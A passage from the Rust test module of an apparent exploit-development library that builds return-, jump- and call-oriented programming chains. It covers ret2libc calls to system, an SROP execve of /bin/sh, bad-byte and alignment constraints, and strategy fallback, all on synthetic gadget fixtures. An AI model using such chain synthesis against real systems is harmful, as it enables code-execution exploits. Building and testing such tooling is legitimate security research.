        let ctx = context(TargetArch::X64, &gadgets, ChainConstraints::default());
        let target = 0x4142_4344_4546_4748u64;

        let plan = jop(&ctx, target, &[]).expect("indirect jump chain");
        assert_eq!(
            plan.gadget_addresses(),
            vec![0x400000, 0x400002],
            "the register is loaded, then the jump gadget runs"
        );
        assert_eq!(
            plan.bytes,
            words(TargetArch::X64, &[0x400000, target, 0x400002])
        );
        assert_eq!(
            plan.gadgets.last().map(|g| g.effect.terminal),
            Some(TerminalKind::IndirectJmp(Reg::Rax))
        );
    }

    #[test]
    fn cop_loads_the_dispatch_register_then_calls() {
        // pop rax ; ret   call rax
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3, 0xff, 0xd0]);
        let ctx = context(TargetArch::X64, &gadgets, ChainConstraints::default());
        let target = 0x4142_4344_4546_4748u64;

        let plan = cop(&ctx, target, &[]).expect("indirect call chain");
        // A `call` enters the callee with rsp at the dispatcher slot, so the
        // setup is 16 bytes and needs one slip to reach 8 mod 16.
        assert_eq!(plan.gadget_addresses(), vec![0x400000, 0x400001, 0x400002]);
        assert_eq!(
            plan.bytes,
            words(TargetArch::X64, &[0x400000, target, 0x400001, 0x400002])
        );
        assert_eq!(
            plan.gadgets.last().map(|g| g.effect.terminal),
            Some(TerminalKind::IndirectCall(Reg::Rax))
        );
        assert_eq!(plan.stack_consumed, 24);
    }

    #[test]
    fn jop_and_cop_report_a_missing_indirect_gadget() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3]);
        let ctx = context(TargetArch::X64, &gadgets, relaxed());
        for (strategy, err) in [
            (SolverStrategy::Jop, jop(&ctx, 0x401000, &[])),
            (SolverStrategy::Cop, cop(&ctx, 0x401000, &[])),
        ] {
            match err.expect_err("no indirect branch in the fixture") {
                RopError::StrategyUnavailable {
                    strategy: reported,
                    reason,
                } => {
                    assert_eq!(reported, strategy);
                    assert!(reason.contains("indirect"), "reason was {reason}");
                }
                other => panic!("unexpected diagnostic: {other}"),
            }
        }
    }

    // -------------------------------------------------------- orchestrator

    #[test]
    fn orchestrator_falls_back_in_ladder_order() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x5f, 0xc3]);
        let target = 0x7fff_f7c5_0d60u64;
        let orchestrator =
            StrategyOrchestrator::new(TargetArch::X64, &gadgets, ChainConstraints::default())
                .with_order(vec![SolverStrategy::Ret2Csu, SolverStrategy::Ret2Libc])
                .with_libc_target(LibcTarget::new("system", target));

        let synthesized = orchestrator
            .solve(&SynthesisGoal::Call {
                target,
                args: vec![0x404040],
            })
            .expect("ret2libc succeeds after ret2csu is unavailable");

        assert_eq!(synthesized.strategy(), SolverStrategy::Ret2Libc);
        assert_eq!(synthesized.failed_attempts().len(), 1);
        assert_eq!(synthesized.failed_attempts()[0].0, SolverStrategy::Ret2Csu);
        assert!(matches!(
            synthesized.failed_attempts()[0].1,
            RopError::StrategyUnavailable {
                strategy: SolverStrategy::Ret2Csu,
                ..
            }
        ));
    }

    #[test]
    fn orchestrator_skips_strategies_that_cannot_serve_the_goal() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3, 0x0f, 0x05]);
        let orchestrator = StrategyOrchestrator::new(TargetArch::X64, &gadgets, relaxed())
            .with_order(vec![
                SolverStrategy::Ret2Libc,
                SolverStrategy::Ret2Csu,
                SolverStrategy::Ret2Syscall,
            ]);

        let attempts = orchestrator.attempts(&SynthesisGoal::Syscall {
            number: 60,
            args: vec![],
        });
        assert_eq!(
            attempts.iter().map(|(s, _)| *s).collect::<Vec<_>>(),
            vec![SolverStrategy::Ret2Syscall],
            "only the syscall strategy serves a Syscall goal"
        );
        assert!(attempts[0].1.is_ok());
    }

    #[test]
    fn orchestrator_reports_the_most_actionable_failure() {
        // Only pop rax exists, so rdx can never be reached.
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3]);
        let orchestrator = StrategyOrchestrator::new(TargetArch::X64, &gadgets, relaxed());
        let err = orchestrator
            .solve(&SynthesisGoal::SetRegisters(BTreeMap::from([(
                Reg::Rdx,
                0x1122_3344_5566_7788u64,
            )])))
            .expect_err("rdx is unreachable");
        match err {
            RopError::MissingRegisterTransfer { target, .. } => {
                assert_eq!(target.0, "rdx");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }
    }

    #[test]
    fn orchestrator_reports_a_goal_no_strategy_serves() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3]);
        let orchestrator = StrategyOrchestrator::new(TargetArch::X64, &gadgets, relaxed())
            .with_order(vec![SolverStrategy::Ret2Syscall]);
        let err = orchestrator
            .solve(&SynthesisGoal::SetRegisters(BTreeMap::from([(
                Reg::Rax,
                1u64,
            )])))
            .expect_err("no configured strategy serves SetRegisters");
        match err {
            RopError::StrategyUnavailable { reason, .. } => {
                assert!(reason.contains("no strategy"), "reason was {reason}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }
    }

    // ------------------------------------------------ strategy diagnostics

    #[test]
    fn ret2libc_without_a_resolved_symbol_is_unavailable() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x5f, 0xc3]);
        let orchestrator = StrategyOrchestrator::new(TargetArch::X64, &gadgets, relaxed());
        let err = orchestrator
            .solve_with(
                SolverStrategy::Ret2Libc,
                &SynthesisGoal::Call {
                    target: 0x401000,
                    args: vec![0x404040],
                },
            )
            .expect_err("no libc target configured");
        match err {
            RopError::StrategyUnavailable { strategy, reason } => {
                assert_eq!(strategy, SolverStrategy::Ret2Libc);
                assert!(reason.contains("libc"), "reason was {reason}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }
    }

    #[test]
    fn ret2libc_rejects_a_target_that_is_not_the_resolved_symbol() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x5f, 0xc3]);
        let orchestrator = StrategyOrchestrator::new(TargetArch::X64, &gadgets, relaxed())
            .with_libc_target(LibcTarget::new("system", 0x7fff_f7c5_0d60));
        let err = orchestrator
            .solve_with(
                SolverStrategy::Ret2Libc,
                &SynthesisGoal::Call {
                    target: 0x401000,
                    args: vec![],
                },
            )
            .expect_err("the goal target is not the resolved symbol");
        match err {
            RopError::StrategyUnavailable { strategy, reason } => {
                assert_eq!(strategy, SolverStrategy::Ret2Libc);
                assert!(reason.contains("system"), "reason was {reason}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }
    }

    #[test]
    fn a_strategy_handed_the_wrong_goal_says_so() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3]);
        let orchestrator = StrategyOrchestrator::new(TargetArch::X64, &gadgets, relaxed());
        for strategy in [
            SolverStrategy::Ret2Syscall,
            SolverStrategy::Srop,
            SolverStrategy::StackPivot,
            SolverStrategy::Jop,
        ] {
            let err = orchestrator
                .solve_with(
                    strategy,
                    &SynthesisGoal::SetRegisters(BTreeMap::from([(Reg::Rax, 1u64)])),
                )
                .expect_err("SetRegisters is not served by this strategy");
            match err {
                RopError::StrategyUnavailable {
                    strategy: reported,
                    reason,
                } => {
                    assert_eq!(reported, strategy);
                    assert!(
                        reason.contains("SetRegisters"),
                        "{strategy} reason was {reason}"
                    );
                }
                other => panic!("{strategy}: unexpected diagnostic {other}"),
            }
        }
    }

    // -------------------------------------------------------- constraints

    #[test]
    fn every_strategy_validates_its_words_against_bad_bytes() {
        // A libc address with null bytes encodes to a banned word.
        let mut nulls = BTreeSet::new();
        nulls.insert(0x00u8);
        let no_nulls = ChainConstraints {
            bad_bytes: nulls.clone(),
            stack_alignment: 0,
            ..ChainConstraints::default()
        };
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x5f, 0xc3]);
        let ctx = context(TargetArch::X64, &gadgets, no_nulls.clone());
        let err = ret2libc(&ctx, &LibcTarget::new("system", 0x7fff_f7c5_0d60), &[])
            .expect_err("the callee address embeds nulls");
        match err {
            RopError::BadByteConflict { context, byte } => {
                assert_eq!(byte, 0x00);
                assert!(context.contains("ret2libc target"), "context was {context}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }

        // The /bin/sh address reaches the frame, so it is checked too. The ban
        // here is a newline, which only the /bin/sh word carries: banning nulls
        // would already stop the `rax = 15` setup, a different failure.
        let mut newlines = BTreeSet::new();
        newlines.insert(0x0au8);
        let no_newlines = ChainConstraints {
            bad_bytes: newlines,
            stack_alignment: 0,
            ..ChainConstraints::default()
        };
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3, 0x0f, 0x05]);
        let ctx = context(TargetArch::X64, &gadgets, no_newlines);
        let err = srop_execve(&ctx, 0x0a40_4040).expect_err("the /bin/sh address carries 0x0a");
        match err {
            RopError::BadByteConflict { context, byte } => {
                assert_eq!(byte, 0x0a);
                assert!(context.contains("/bin/sh"), "context was {context}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }

        // The csu dispatch register carries the callee address into the payload.
        let gadgets = csu_fixture();
        let pair = detect_csu_pair(&gadgets).expect("widget pair");
        let ctx = context(TargetArch::X64, &gadgets, no_nulls);
        let err = ret2csu(&ctx, &pair, 0x7fff_f7c5_0d60, None, &[])
            .expect_err("the callee address embeds nulls");
        match err {
            RopError::BadByteConflict { context, .. } => {
                assert!(context.contains("csu callee"), "context was {context}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }
    }

    #[test]
    fn every_strategy_honors_the_length_budget() {
        let budget = ChainConstraints {
            max_bytes: Some(8),
            stack_alignment: 0,
            ..ChainConstraints::default()
        };
        let target = 0x7fff_f7c5_0d60u64;

        let gadgets = extract(TargetArch::X64, 0x400000, &[0x5f, 0xc3]);
        let ctx = context(TargetArch::X64, &gadgets, budget.clone());
        let err = ret2libc(&ctx, &LibcTarget::new("system", target), &[0x404040])
            .expect_err("three words do not fit in eight bytes");
        match err {
            RopError::LengthExceeded {
                max_bytes,
                actual_bytes,
            } => {
                assert_eq!(max_bytes, 8);
                assert!(actual_bytes > 8, "actual was {actual_bytes}");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }

        let gadgets = extract(TargetArch::X64, 0x400000, &[0x58, 0xc3, 0xff, 0xe0]);
        let ctx = context(TargetArch::X64, &gadgets, budget);
        let err = jop(&ctx, target, &[]).expect_err("two words do not fit in eight bytes");
        assert!(matches!(err, RopError::LengthExceeded { max_bytes: 8, .. }));
    }

    #[test]
    fn a_banned_slip_gadget_turns_alignment_into_a_diagnostic() {
        // A cdecl call needs no argument setup, so the only thing standing
        // between the payload and the callee is the parity slip. The one plain
        // ret sits at an address carrying 0x0a, which the ban forbids.
        let gadgets = extract(TargetArch::X86, 0x0804_a00a, &[0xc3]);
        let mut bad = BTreeSet::new();
        bad.insert(0x0au8);
        let constraints = ChainConstraints {
            bad_bytes: bad,
            stack_alignment: 16,
            ..ChainConstraints::default()
        };
        let ctx = context(TargetArch::X86, &gadgets, constraints);
        let err = ret2libc(
            &ctx,
            &LibcTarget::new("system", 0x0804_b0c0),
            &[0xdead_beef],
        )
        .expect_err("no usable slip gadget");
        match err {
            RopError::UnalignedStack {
                required,
                actual_mod,
                missing_ret_gadget,
            } => {
                assert_eq!(required, 16);
                assert_eq!(actual_mod, 4, "a bare payload leaves esp % 16 == 4");
                assert!(missing_ret_gadget, "the slip gadget exists but is banned");
            }
            other => panic!("unexpected diagnostic: {other}"),
        }
    }

    #[test]
    fn preserve_regs_excludes_clobbering_setup_gadgets() {
        // pop rdi ; pop rsi ; ret clobbers the preserved rsi, so rdi alone fails.
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x5f, 0x5e, 0xc3]);
        let constraints = ChainConstraints {
            preserve_regs: BTreeSet::from([Reg::Rsi]),
            stack_alignment: 0,
            ..ChainConstraints::default()
        };
        let ctx = context(TargetArch::X64, &gadgets, constraints);
        let err = ret2libc(&ctx, &LibcTarget::new("system", 0x401000), &[0x404040])
            .expect_err("the only rdi producer clobbers rsi");
        assert!(
            matches!(err, RopError::MissingRegisterTransfer { .. }),
            "unexpected diagnostic: {err}"
        );
    }

    // --------------------------------------------------------- determinism

    #[test]
    fn repeated_runs_produce_identical_payloads() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0x5f, 0xc3, 0x5e, 0xc3]);
        let target = 0x7fff_f7c5_0d60u64;
        let build = || {
            let ctx = context(TargetArch::X64, &gadgets, ChainConstraints::default());
            ret2libc(
                &ctx,
                &LibcTarget::new("system", target),
                &[0x404040, 0x2122_3344],
            )
            .expect("chain")
        };
        let first = build();
        for _ in 0..3 {
            let again = build();
            assert_eq!(first.bytes, again.bytes);
            assert_eq!(first.gadget_addresses(), again.gadget_addresses());
        }
    }

    #[test]
    fn abi_tables_match_each_calling_convention() {
        assert_eq!(
            arg_registers(TargetArch::X64, 2).unwrap(),
            vec![Reg::Rdi, Reg::Rsi]
        );
        assert!(
            arg_registers(TargetArch::X86, 3).unwrap().is_empty(),
            "cdecl passes every argument on the stack, so it has no register limit"
        );
        assert_eq!(
            arg_registers(TargetArch::AArch64, 3).unwrap(),
            vec![Reg::X(0), Reg::X(1), Reg::X(2)]
        );
        assert_eq!(
            arg_registers(TargetArch::Arm, 2).unwrap(),
            vec![Reg::X(0), Reg::X(1)]
        );
        assert_eq!(
            arg_registers(TargetArch::RiscV64, 2).unwrap(),
            vec![Reg::X(10), Reg::X(11)]
        );

        let (nr, regs) = syscall_registers(TargetArch::X64, 3).unwrap();
        assert_eq!(nr, Reg::Rax);
        assert_eq!(regs, vec![Reg::Rdi, Reg::Rsi, Reg::Rdx]);

        let (nr, regs) = syscall_registers(TargetArch::X86, 6).unwrap();
        assert_eq!(nr, Reg::Rax);
        assert_eq!(
            regs,
            vec![Reg::Rbx, Reg::Rcx, Reg::Rdx, Reg::Rsi, Reg::Rdi, Reg::Rbp],
            "int 0x80 argument registers"
        );

        assert_eq!(
            syscall_registers(TargetArch::AArch64, 1).unwrap().0,
            Reg::X(8)
        );
        assert_eq!(syscall_registers(TargetArch::Arm, 1).unwrap().0, Reg::X(7));
        assert_eq!(
            syscall_registers(TargetArch::RiscV64, 1).unwrap().0,
            Reg::X(17)
        );

        assert!(arg_registers(TargetArch::X64, 7).is_err());
        assert!(syscall_registers(TargetArch::X64, 7).is_err());
    }

    #[test]
    fn default_ladder_is_the_documented_order() {
        let gadgets = extract(TargetArch::X64, 0x400000, &[0xc3]);
        let orchestrator = StrategyOrchestrator::new(TargetArch::X64, &gadgets, relaxed());
        assert_eq!(orchestrator.order(), DEFAULT_STRATEGY_ORDER.as_slice());
        assert_eq!(
            DEFAULT_STRATEGY_ORDER.map(|s| s.as_str()),
            [
                "direct-rop",
                "ret2libc",
                "ret2csu",
                "ret2syscall",
                "srop",
                "stack-pivot",
                "jop",
                "cop"
            ]
        );
    }
}
